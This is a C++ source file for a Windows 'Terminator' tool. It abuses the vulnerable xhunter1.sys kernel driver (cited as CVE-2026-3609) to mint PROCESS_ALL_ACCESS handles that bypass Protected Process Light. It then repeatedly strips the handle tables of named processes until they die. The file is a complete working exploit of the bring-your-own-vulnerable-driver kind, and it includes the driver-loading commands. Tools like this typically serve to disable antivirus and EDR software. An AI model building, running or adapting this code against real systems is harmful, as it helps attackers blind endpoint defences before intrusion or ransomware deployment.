#include <Windows.h>
#include <TlHelp32.h>
#include <winternl.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <functional>

namespace {
    // ─── Protocol constants (legacy xhunter1.sys, CVE-2026-3609) ──────────────────────
    // Transport: IRP_MJ_WRITE (WriteFile), fixed 624-byte request / 762-byte response.
    // PoC: https://github.com/BlackSnufkin/BYOVD/tree/main/Xhunter1-Killer (src/main.rs)
    //       https://github.com/BlackSnufkin/AxHunter (axhunter_v1/src/driver.rs)
    constexpr DWORD REQ_SIZE         = 0x270;   // 624
    constexpr DWORD RESP_SIZE        = 762;
    constexpr DWORD XHUNTER_MAGIC    = 0x345821AB;
    constexpr DWORD XOR_KEY          = 0x41414141;

    constexpr DWORD CMD_OPEN_PROCESS   = 785;   // kernel-minted PROCESS_ALL_ACCESS handle (PPL bypass)
    constexpr DWORD CMD_CLOSE_HANDLE   = 800;   // ObSetHandleAttributes(KernelMode) + ZwClose
    constexpr DWORD PROCESS_ALL_ACCESS_F = 0x1FFFFF;

    // Request layout
    constexpr SIZE_T REQ_OFF_LENGTH   = 0x00;   // u32 = REQ_SIZE
    constexpr SIZE_T REQ_OFF_MAGIC    = 0x04;   // u32 = XHUNTER_MAGIC
    constexpr SIZE_T REQ_OFF_XOR_KEY  = 0x08;   // u32 = XOR_KEY
    constexpr SIZE_T REQ_OFF_OPCODE   = 0x0C;   // u32 opcode
    constexpr SIZE_T REQ_OFF_RESP_PTR = 0x10;   // u64 user VA of the 762-byte response buffer
    constexpr SIZE_T REQ_OFF_ARG0     = 0x18;   // cmd785: pid (u32)   | cmd800: target proc handle (u64)
    constexpr SIZE_T REQ_OFF_ARG1     = 0x1C;   // cmd785: access mask (u32)
    constexpr SIZE_T REQ_OFF_ARG2     = 0x20;   // cmd800: victim handle to close (u64)

    // Response layout
    constexpr SIZE_T RESP_OFF_STATUS = 0x0C;    // NTSTATUS
    constexpr SIZE_T RESP_OFF_HANDLE = 0x10;    // u64 handle (cmd 785)

    constexpr DWORD SYS_EXT_HANDLE_INFO      = 0x40; // SystemExtendedHandleInformation
    constexpr DWORD STATUS_INFO_LEN_MISMATCH = 0xC0000004;
    constexpr DWORD SE_DEBUG_PRIVILEGE       = 20;

    // Legacy service name is "xhunter" → \\\\.\\xhunter; if the service was
    // registered as "xhunter1" the device is \\\\.\\xhunter1 (PoC README).
    constexpr const wchar_t* DRIVER_PATH_1 = L"\\\\.\\xhunter";
    constexpr const wchar_t* DRIVER_PATH_2 = L"\\\\.\\xhunter1";

    // Signatures follow winternl.h / ntdll; resolved via GetProcAddress (ntdll is not
    // in MinGW's implicit link set).
    typedef NTSTATUS (NTAPI *RtlAdjustPrivilegeFn)(UINT Privilege, UCHAR bEnablePrivilege,
                                                   UCHAR bForCurrentThread, UCHAR* pbWasEnabled);
    typedef NTSTATUS (NTAPI *NtQuerySystemInformationFn)(SYSTEM_INFORMATION_CLASS SystemInformationClass,
                                                         PVOID SystemInformation,
                                                         ULONG SystemInformationLength,
                                                         PULONG ReturnLength);

    FARPROC ntProc(const char* name) {
        static HMODULE ntdll = GetModuleHandleA("ntdll.dll");
        return ntdll ? GetProcAddress(ntdll, name) : nullptr;
    }

    template <typename T>
    T ntFn(const char* name) {
        T fn = nullptr;
        FARPROC p = ntProc(name);
        if (p != nullptr) memcpy(&fn, &p, sizeof fn); // avoids -Wcast-function-type
        return fn;
    }

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }

    void putU32(unsigned char* base, SIZE_T off, DWORD v) { memcpy(base + off, &v, sizeof v); }
    void putU64(unsigned char* base, SIZE_T off, ULONGLONG v) { memcpy(base + off, &v, sizeof v); }
    DWORD getU32(const unsigned char* base, SIZE_T off) { DWORD v; memcpy(&v, base + off, sizeof v); return v; }
    ULONGLONG getU64(const unsigned char* base, SIZE_T off) { ULONGLONG v; memcpy(&v, base + off, sizeof v); return v; }

    struct CmdResult {
        LONG status;
        std::vector<unsigned char> resp;
    };

    /// Send one xhunter1 command, return (NTSTATUS, full response buffer).
    CmdResult sendCmd(HANDLE device, DWORD opcode, const std::function<void(unsigned char*)>& fill) {
        std::vector<unsigned char> req(REQ_SIZE, 0);
        std::vector<unsigned char> resp(RESP_SIZE, 0);

        putU32(req.data(), REQ_OFF_LENGTH, REQ_SIZE);
        putU32(req.data(), REQ_OFF_MAGIC, XHUNTER_MAGIC);
        putU32(req.data(), REQ_OFF_XOR_KEY, XOR_KEY);
        putU32(req.data(), REQ_OFF_OPCODE, opcode);
        putU64(req.data(), REQ_OFF_RESP_PTR, (ULONGLONG)(uintptr_t)resp.data());
        fill(req.data());

        DWORD written = 0;
        if (!WriteFile(device, req.data(), (DWORD)req.size(), &written, nullptr)) {
            return { -1, resp };
        }
        return { (LONG)getU32(resp.data(), RESP_OFF_STATUS), std::move(resp) };
    }

    /// Cmd 785 — kernel-minted PROCESS_ALL_ACCESS handle on pid. Defeats PPL.
    ULONGLONG cmdOpenProcess(HANDLE device, DWORD pid) {
        CmdResult r = sendCmd(device, CMD_OPEN_PROCESS, [pid](unsigned char* p) {
            putU32(p, REQ_OFF_ARG0, pid);
            putU32(p, REQ_OFF_ARG1, PROCESS_ALL_ACCESS_F);
        });
        if (r.status < 0) return 0;
        ULONGLONG h = getU64(r.resp.data(), RESP_OFF_HANDLE);
        return h;
    }

    /// Cmd 800 — close victim inside target_handle's handle table (KeStackAttachProcess;
    /// the driver strips ProtectFromClose first).
    bool cmdCloseHandle(HANDLE device, ULONGLONG targetHandle, ULONGLONG victim) {
        CmdResult r = sendCmd(device, CMD_CLOSE_HANDLE, [&](unsigned char* p) {
            putU64(p, REQ_OFF_ARG0, targetHandle);
            putU64(p, REQ_OFF_ARG2, victim);
        });
        return r.status >= 0;
    }

    /// Enumerate every handle owned by targetPid via
    /// NtQuerySystemInformation(SystemExtendedHandleInformation=0x40).
    std::vector<ULONGLONG> enumerateProcessHandles(DWORD targetPid) {
        std::vector<ULONGLONG> out;
        SIZE_T size = 0x100000;
        std::vector<unsigned char> buf(size, 0);
        BOOL ok = FALSE;

        NtQuerySystemInformationFn qsi = ntFn<NtQuerySystemInformationFn>("NtQuerySystemInformation");
        if (qsi == nullptr) return out;

        for (;;) {
            ULONG needed = 0;
            LONG st = qsi((SYSTEM_INFORMATION_CLASS)SYS_EXT_HANDLE_INFO,
                          buf.data(), (ULONG)buf.size(), &needed);
            if (st == 0) { ok = TRUE; break; }
            if ((DWORD)st == STATUS_INFO_LEN_MISMATCH) {
                SIZE_T grown = (SIZE_T)needed + 0x10000;
                if (grown < buf.size() * 2) grown = buf.size() * 2;
                buf.assign(grown, 0);
                continue;
            }
            break;
        }
        if (!ok) return out;

        // SYSTEM_HANDLE_INFORMATION_EX:
        //   +0x00 NumberOfHandles (u64), +0x08 Reserved, +0x10 Handles[]
        // Entry (40B): +0x00 Object, +0x08 UniqueProcessId (u64), +0x10 HandleValue (u64)
        const SIZE_T count = (SIZE_T)getU64(buf.data(), 0x00);
        for (SIZE_T i = 0; i < count; ++i) {
            const SIZE_T off = 0x10 + i * 40;
            if (off + 40 > buf.size()) break;
            DWORD pid = (DWORD)getU64(buf.data(), off + 8);
            if (pid != targetPid) continue;
            out.push_back(getU64(buf.data(), off + 16));
        }
        return out;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    RtlAdjustPrivilegeFn adjPriv = ntFn<RtlAdjustPrivilegeFn>("RtlAdjustPrivilege");
    UCHAR wasEnabled = 0;
    if (adjPriv != nullptr && adjPriv(SE_DEBUG_PRIVILEGE, 1, 0, &wasEnabled) == 0) {
        printf("[+] SeDebugPrivilege enabled\n");
    } else {
        printf("[!] SeDebugPrivilege not granted — tier-1 OpenProcess will likely be denied on PPL targets (run elevated)\n");
    }

    HANDLE hDevice = CreateFileW(DRIVER_PATH_1, GENERIC_WRITE, 0, nullptr,
                                 OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDevice == INVALID_HANDLE_VALUE) {
        // Service registered as "xhunter1" → device \\\\.\\xhunter1
        hDevice = CreateFileW(DRIVER_PATH_2, GENERIC_WRITE, 0, nullptr,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    }
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle. Error: %lu\n", GetLastError());
        printf("    Driver must be loaded first (this tool does not manage the driver lifecycle):\n");
        printf("        sc create xhunter type= kernel binPath= C:\\path\\to\\xhunter1.sys\n");
        printf("        sc start  xhunter\n");
        return;
    }
    printf("[+] Connected to driver. Monitoring for processes...\n");

    while (true) {
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            printf("[*] Targeting PID %lu...\n", pid);

            // Enumerate the target's handle table once — same list whether the
            // process handle came from OpenProcess or cmd 785.
            std::vector<ULONGLONG> handles = enumerateProcessHandles(pid);
            if (handles.empty()) {
                printf("[-] No handles enumerated for PID %lu\n", pid);
                continue;
            }
            printf("[+] PID %lu has %zu open handles\n", pid, handles.size());

            const ULONGLONG probe = handles[0];
            ULONGLONG working = 0;

            // Tier 1 — minimum privileges via OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION).
            HANDLE h1 = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
            if (h1 != NULL) {
                printf("[+] Tier 1 handle ......... 0x%lx (OpenProcess PROCESS_QUERY_LIMITED_INFORMATION)\n", (LONG_PTR)h1);
                if (cmdCloseHandle(hDevice, (ULONGLONG)(ULONG_PTR)h1, probe)) {
                    printf("[+] Probe stomp accepted with tier-1 handle.\n");
                    working = (ULONGLONG)(ULONG_PTR)h1;
                } else {
                    printf("[!] Probe stomp refused with tier-1 handle — escalating.\n");
                    CloseHandle(h1);
                }
            } else {
                printf("[!] OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION) denied. Error: %lu\n", GetLastError());
            }

            // Tier 2 — cmd 785, kernel-minted PROCESS_ALL_ACCESS handle (defeats PPL).
            if (working == 0) {
                printf("[*] Tier 2: cmd 785 — minting PPL-bypassing PROCESS_ALL_ACCESS handle...\n");
                working = cmdOpenProcess(hDevice, pid);
                if (working == 0) {
                    printf("[-] cmd 785 failed for PID %lu\n", pid);
                    continue;
                }
                printf("[+] Tier 2 handle ......... 0x%llX (cmd 785 kernel-minted PROCESS_ALL_ACCESS)\n",
                       (unsigned long long)working);
                if (!cmdCloseHandle(hDevice, working, probe)) {
                    printf("[-] cmd 800 refused tier-2 handle for PID %lu\n", pid);
                    continue;
                }
            }

            // Stomp the rest of the handle table.
            size_t ok = 1, fail = 0;
            for (size_t i = 1; i < handles.size(); ++i) {
                if (cmdCloseHandle(hDevice, working, handles[i])) ++ok; else ++fail;
            }
            printf("[+] Handle stomp: closed %zu, refused %zu (of %zu)\n", ok, fail, handles.size());
            CloseHandle((HANDLE)(ULONG_PTR)working);
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
